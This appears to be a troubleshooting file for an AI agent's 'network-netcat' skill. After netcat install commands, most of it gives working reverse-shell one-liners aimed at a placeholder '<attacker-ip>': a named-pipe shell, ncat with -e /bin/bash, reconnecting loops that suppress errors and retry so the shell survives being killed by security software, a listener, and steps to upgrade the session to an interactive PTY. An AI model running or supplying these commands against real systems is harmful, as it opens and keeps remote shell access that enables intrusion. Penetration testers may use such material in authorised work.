# Troubleshooting

Detailed troubleshooting for the `network-netcat` skill, moved out of SKILL.md to keep it concise. Load when the SKILL.md summary is not enough.

### Issue: "nc: command not found"

**Solutions**:
```bash
# Install netcat (Ubuntu/Debian)
sudo apt-get install netcat-traditional
sudo apt-get install netcat-openbsd

# Install ncat (Nmap project, more features)
sudo apt-get install ncat

# Check available version
which nc ncat netcat
```

### Issue: "-e flag not supported"

**Solution**: Use alternative technique with named pipes:

```bash
# Linux reverse shell without -e
rm /tmp/f; mkfifo /tmp/f
cat /tmp/f | /bin/sh -i 2>&1 | nc <attacker-ip> 4444 > /tmp/f

# Or use ncat which supports -e
ncat <attacker-ip> 4444 -e /bin/bash
```

### Issue: Connection Dies Immediately

**Causes**:
- Firewall blocking connection
- No interactive prompt keeping connection alive
- Process killed by security software

**Solutions**:
```bash
# Keep connection alive with while loop
while true; do nc <attacker-ip> 4444 -e /bin/bash; sleep 10; done

# Use ncat with keep-alive
ncat -lvnp 4444 --keep-open

# Add reconnection logic
while true; do nc <attacker-ip> 4444 -e /bin/bash 2>/dev/null; sleep 60; done
```

### Issue: Can't Get Interactive Shell

**Solutions**:
```bash
# Upgrade to PTY shell
python -c 'import pty; pty.spawn("/bin/bash")'

# Set terminal type
export TERM=xterm

# Enable raw mode (for Ctrl+C, etc.)
# On attacker machine, background shell with Ctrl+Z:
stty raw -echo; fg
```
